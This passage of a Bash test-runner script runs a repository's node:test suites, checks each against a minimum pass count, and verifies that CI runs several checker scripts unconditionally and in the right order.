        fail "spec reading order: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=12): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_stamped_heads() {
    echo ""
    echo "=== Test: stamped-heads.js (node:test suite) ==="

    local out="$TEST_DIR/stamped-heads-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-stamped-heads.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 10 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 10 ]]; then
        pass "stamped heads: node:test suite is green ($pass_n passed)"
    else
        fail "stamped heads: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=10): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_workflow_timeouts() {
    echo ""
    echo "=== Test: workflow job timeouts (node:test suite) ==="

    local out="$TEST_DIR/workflow-timeouts-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-workflow-timeouts.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 5 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 5 ]]; then
        pass "workflow timeouts: node:test suite is green ($pass_n passed)"
    else
        fail "workflow timeouts: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=5): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_health_escalation() {
    echo ""
    echo "=== Test: health audit escalation (node:test suite) ==="

    local out="$TEST_DIR/health-escalation-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-health-escalation.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 12 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 12 ]]; then
        pass "health escalation: node:test suite is green ($pass_n passed)"
    else
        fail "health escalation: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=12): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_workflow_run_expressions() {
    echo ""
    echo "=== Test: no expression inside a workflow run block (node:test suite) ==="

    local out="$TEST_DIR/workflow-run-expressions-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-workflow-run-expressions.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 3 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 3 ]]; then
        pass "workflow run expressions: node:test suite is green ($pass_n passed)"
    else
        fail "workflow run expressions: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=3): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_live_work() {
    echo ""
    echo "=== Test: live-work.js (node:test suite) ==="

    local out="$TEST_DIR/live-work-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-live-work.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 12 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 12 ]]; then
        pass "live work: node:test suite is green ($pass_n passed)"
    else
        fail "live work: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=12): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_base_md_merge_window() {
    echo ""
    echo "=== Test: base-md-merge-window.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "base.md merge window: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/base-md-merge-window-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-base-md-merge-window.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 14 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 14 ]]; then
        pass "base.md merge window: node:test suite is green ($pass_n passed)"
    else
        fail "base.md merge window: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=14): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_actions_minutes() {
    echo ""
    echo "=== Test: actions-minutes.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "actions minutes: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/actions-minutes-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-actions-minutes.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 28 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 28 ]]; then
        pass "actions minutes: node:test suite is green ($pass_n passed)"
    else
        fail "actions minutes: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=28): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_guidance_overlap() {
    echo ""
    echo "=== Test: guidance-overlap.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "guidance overlap: node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/guidance-overlap-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-guidance-overlap.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 9 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 9 ]]; then
        pass "guidance overlap: node:test suite is green ($pass_n passed)"
    else
        fail "guidance overlap: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=9): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_language_fit() {
    echo ""
    echo "=== Test: language-fit.js (node:test suite) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "language fit: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/language-fit-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-language-fit.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 24 is the suite's count, so a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 24 ]]; then
        pass "language fit: node:test suite is green ($pass_n passed)"
    else
        fail "language fit: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=24): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_routine_merge_gate() {
    echo ""
    echo "=== Test: routine-merge-gate.js (node:test suite) ==="

    # Same non-silent-skip rule as the discrepancy alert gate: the script
    # parses the PR body with markdown-it, so a missing node_modules must fail
    # loudly, never skip. CI installs it with `npm ci`.
    if [[ ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "routine merge gate: node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/routine-merge-gate-tap.txt" rc=0
    # NEVER pipe this — the script runs under `set -euo pipefail`, and a pipe's
    # exit status belongs to the LAST command in it, not to `node --test`.
    # Capture to a file and read $? straight off the command instead.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-routine-merge-gate.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # A minimum count is the cheapest proof anything actually ran: a suite that
    # merely `require()`d the module and defined zero tests would otherwise
    # exit 0 with "# pass 0". 64 is the suite's actual count, so a test
    # deleted without updating this number fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 64 ]]; then
        pass "routine merge gate: node:test suite is green ($pass_n passed)"
    else
        fail "routine merge gate: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=64): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_eval_protected() {
    echo ""
    echo "=== Test: eval-protected.js (node:test suite) ==="

    # Same non-silent-skip rule as the merge gate: the script parses base.md
    # with markdown-it and the coverage file with yaml, so a missing
    # node_modules must fail loudly. CI installs it with `npm ci`.
    local dep
    for dep in markdown-it yaml; do
        if [[ ! -d "$REPO_ROOT/node_modules/$dep" ]]; then
            fail "eval protected: node_modules/$dep is missing — run \`npm ci\` first"
            return
        fi
    done

    local out="$TEST_DIR/eval-protected-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-eval-protected.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 73 is the suite's actual count, so a test deleted without updating this
    # number fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 73 ]]; then
        pass "eval protected: node:test suite is green ($pass_n passed)"
    else
        fail "eval protected: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=73): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

test_fleet_guidance_mirror() {
    echo ""
    echo "=== Test: check-fleet-guidance-mirror.js (evidence pointers + markers) ==="

    # Same non-silent-skip rule as the other node suites: never skip on a
    # missing dependency (the CI wiring check below needs the yaml package).
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "fleet guidance mirror: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/fleet-guidance-mirror-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-fleet-guidance-mirror.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 16 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 16 ]]; then
        pass "fleet guidance mirror: node:test suite is green ($pass_n passed)"
    else
        fail "fleet guidance mirror: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=16): $(tail -20 "$out" | tr '\n' ' ')"
    fi

    # The checker only protects anything if CI runs it. Unconditional (no
    # `if:`): it must report on every pull request and push to main.
    local facts="$TEST_DIR/fleet-guidance-mirror-step.txt"
    if workflow_step_by_run "$REPO_ROOT/.github/workflows/ci.yml" "check-fleet-guidance-mirror.js" checks > "$facts" 2>/dev/null \
            && grep -qxF -- "found" "$facts" && grep -qxF -- "if -" "$facts"; then
        pass "fleet guidance mirror: ci.yml's checks job runs the checker unconditionally"
    else
        fail "fleet guidance mirror: ci.yml's checks job should run node scripts/check-fleet-guidance-mirror.js with no if: — got: $(tr '\n' ' ' < "$facts" 2>/dev/null)"
    fi

    # Order matters: a failed step skips every later one that lacks
    # `if: always()`, and the integration suite compares the same files, so
    # nothing that can fail may run ahead of the checker, or its fix-naming
    # message is the one hidden. Since the shard split the suite runs in the
    # `suite` job, so that means: the suite step is not in `checks` at all,
    # `checks` does not `needs:` the suite (a red shard would skip it), and
    # inside `checks` only setup and the warn-only Markdown step precede it.
    local wf="$REPO_ROOT/.github/workflows/ci.yml"
    local names="$TEST_DIR/fleet-guidance-mirror-step-names.txt" suite_names="$TEST_DIR/fleet-guidance-mirror-suite-names.txt"
    if workflow_step_names "$wf" checks > "$names" 2>/dev/null && workflow_step_names "$wf" suite > "$suite_names" 2>/dev/null; then
        local mirror_line before
        mirror_line=$(grep -nxF -- "Guidance markers and evidence pointers" "$names" | head -1 | cut -d: -f1) || mirror_line=""
        if [[ -n "$mirror_line" ]]; then
            before=$(head -n $((mirror_line - 1)) "$names" | grep -vxF -e "-" -e "Setup Node" -e "Install the workflow parser" \
                -e "Agent Markdown warnings (spelling, dangling references)" | tr '\n' ' ') || before=""
        fi
        if [[ -n "$mirror_line" && -z "$before" ]] && grep -qxF -- "Run integration tests" "$suite_names" \
                && ! grep -qxF -- "Run integration tests" "$names"; then
            pass "fleet guidance mirror: the checker runs in checks ahead of every step that can fail, and the suite runs in its own job"
        else
            fail "fleet guidance mirror: expected 'Guidance markers and evidence pointers' in checks after only setup and the Markdown warnings, and 'Run integration tests' in suite only — got mirror at ${mirror_line:-missing}, failing steps before it: '${before:-}'"
        fi
    else
        fail "fleet guidance mirror: could not read the checks and suite jobs' step names"
    fi
    local checks_needs
    checks_needs=$(node -e '
const YAML = require(process.argv[1] + "/node_modules/yaml");
const d = YAML.parse(require("node:fs").readFileSync(process.argv[2], "utf8"));
const j = d && d.jobs && d.jobs.checks;
process.stdout.write(!j ? "no-job" : j.needs === undefined ? "none" : JSON.stringify(j.needs));
' "$REPO_ROOT" "$wf" 2>/dev/null) || checks_needs="unparsed"
    if [[ "$checks_needs" == none ]]; then
        pass "fleet guidance mirror: the checks job needs nothing, so a red shard cannot skip the checker"
    else
        fail "fleet guidance mirror: the checks job should have no needs: — got $checks_needs"
    fi
}

test_check_agent_markdown() {
    echo ""
    echo "=== Test: check-agent-markdown.js (warn-only spelling + dangling-reference checks) ==="

    # Same non-silent-skip rule as the other node suites: the script needs
    # markdown-it and the suite's CI-wiring test needs yaml.
    if [[ ! -d "$REPO_ROOT/node_modules/markdown-it" || ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "agent markdown check: node_modules/markdown-it or yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/check-agent-markdown-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-check-agent-markdown.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 76 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 76 ]]; then
        pass "agent markdown check: node:test suite is green ($pass_n passed)"
    else
        fail "agent markdown check: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=76): $(tail -20 "$out" | tr '\n' ' ')"
    fi
}

# The CI shard partition (scripts/check-ci-shards.js). The node:test suite
# covers the checker's verdicts on fixtures, the real ci.yml, and a scratch
# copy with a group removed; this wrapper adds that CI actually runs it, in
# `checks`, unconditionally. Without that step a group added to TEST_GROUPS
# but to no shard stops running in CI while every shard stays green.
test_check_ci_shards() {
    echo ""
    echo "=== Test: check-ci-shards.js (every test group in exactly one CI shard) ==="

    # Same non-silent-skip rule as the other node suites.
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "ci shards: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/check-ci-shards-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command. Run
    # without TEST_GROUPS_ONLY/TEST_GROUP so the checker's own child sees the
    # same environment CI's checks job gives it (it drops both anyway).
    env -u TEST_GROUPS_ONLY -u TEST_GROUP node --test --test-reporter=tap "$REPO_ROOT/test/test-check-ci-shards.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 18 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 18 ]]; then
        pass "ci shards: node:test suite is green ($pass_n passed)"
    else
        fail "ci shards: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=18): $(tail -20 "$out" | tr '\n' ' ')"
    fi

    local facts="$TEST_DIR/check-ci-shards-step.txt"
    if workflow_step_by_run "$REPO_ROOT/.github/workflows/ci.yml" "check-ci-shards.js" checks > "$facts" 2>/dev/null \
            && grep -qxF -- "found" "$facts" && grep -qxF -- "if -" "$facts"; then
        pass "ci shards: ci.yml's checks job runs the checker unconditionally"
    else
        fail "ci shards: ci.yml's checks job should run node scripts/check-ci-shards.js with no if: — got: $(tr '\n' ' ' < "$facts" 2>/dev/null)"
    fi
}

# The agent-checks description gate (scripts/check-agent-check-descriptions.js).
# The node:test suite covers the gate's verdicts on fixtures and the real
# runner; this wrapper adds that CI actually runs it, in `checks`,
# unconditionally. Without that step a check added to the runner without a
# description ships, and the explorer shows a placeholder on its page.
test_check_agent_check_descriptions() {
    echo ""
    echo "=== Test: check-agent-check-descriptions.js (every agent-checks check described) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "check descriptions: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/check-agent-check-descriptions-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-check-agent-check-descriptions.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 9 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 9 ]]; then
        pass "check descriptions: node:test suite is green ($pass_n passed)"
    else
        fail "check descriptions: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=9): $(tail -20 "$out" | tr '\n' ' ')"
    fi

    local facts="$TEST_DIR/check-agent-check-descriptions-step.txt"
    if workflow_step_by_run "$REPO_ROOT/.github/workflows/ci.yml" "check-agent-check-descriptions.js" checks > "$facts" 2>/dev/null \
            && grep -qxF -- "found" "$facts" && grep -qxF -- "if -" "$facts"; then
        pass "check descriptions: ci.yml's checks job runs the gate unconditionally"
    else
        fail "check descriptions: ci.yml's checks job should run node scripts/check-agent-check-descriptions.js with no if: — got: $(tr '\n' ' ' < "$facts" 2>/dev/null)"
    fi
}

# The guidance section description gate (scripts/check-section-descriptions.js).
# Same shape as test_check_agent_check_descriptions: the node:test suite covers
# the verdicts, and this wrapper adds that CI runs it in `checks` with no if:.
test_check_section_descriptions() {
    echo ""
    echo "=== Test: check-section-descriptions.js (every guidance section described) ==="

    if [[ ! -d "$REPO_ROOT/node_modules/yaml" ]]; then
        fail "section descriptions: node_modules/yaml is missing — run \`npm ci\` first"
        return
    fi

    local out="$TEST_DIR/check-section-descriptions-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-check-section-descriptions.js" > "$out" 2>&1 || rc=$?

    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)

    # 9 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 9 ]]; then
        pass "section descriptions: node:test suite is green ($pass_n passed)"
    else
        fail "section descriptions: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=9): $(tail -20 "$out" | tr '\n' ' ')"
    fi

    local facts="$TEST_DIR/check-section-descriptions-step.txt"
    if workflow_step_by_run "$REPO_ROOT/.github/workflows/ci.yml" "check-section-descriptions.js" checks > "$facts" 2>/dev/null \
            && grep -qxF -- "found" "$facts" && grep -qxF -- "if -" "$facts"; then
        pass "section descriptions: ci.yml's checks job runs the gate unconditionally"
    else
        fail "section descriptions: ci.yml's checks job should run node scripts/check-section-descriptions.js with no if: — got: $(tr '\n' ' ' < "$facts" 2>/dev/null)"
    fi
}

# This repo is excluded from its own sync, so its .gitattributes is committed
# by hand; this is what stops it drifting from what consumers receive.
test_self_hosted_gitattributes() {
    echo ""
    echo "=== Test: this repo's own .gitattributes carries the hook-script LF line ==="

    local f="$REPO_ROOT/.gitattributes" got hook
    got=$("$REPO_ROOT/scripts/hook-eol-gitattributes.sh" status "$f")
    if [[ "$got" == present ]]; then
        pass "self-hosted .gitattributes: the managed line is present"
    else
        fail "self-hosted .gitattributes: the managed line is $got — nothing syncs this repo, add it by hand"
    fi
    if grep -qxF -- "$GATTR_COMMENT_T" "$f" 2>/dev/null; then
        pass "self-hosted .gitattributes: the managed comment is present"
    else
        fail "self-hosted .gitattributes: the managed comment is present"
    fi
    for hook in "$REPO_ROOT"/.claude/hooks/*.sh; do
        got=$(GIT_CONFIG_NOSYSTEM=1 git -C "$REPO_ROOT" check-attr eol -- ".claude/hooks/${hook##*/}")
        if [[ "$got" == *": eol: lf" ]]; then
            pass "self-hosted .gitattributes: ${hook##*/} resolves to eol=lf"
        else
            fail "self-hosted .gitattributes: ${hook##*/} resolves to eol=lf — got: $got"
        fi
    done
}
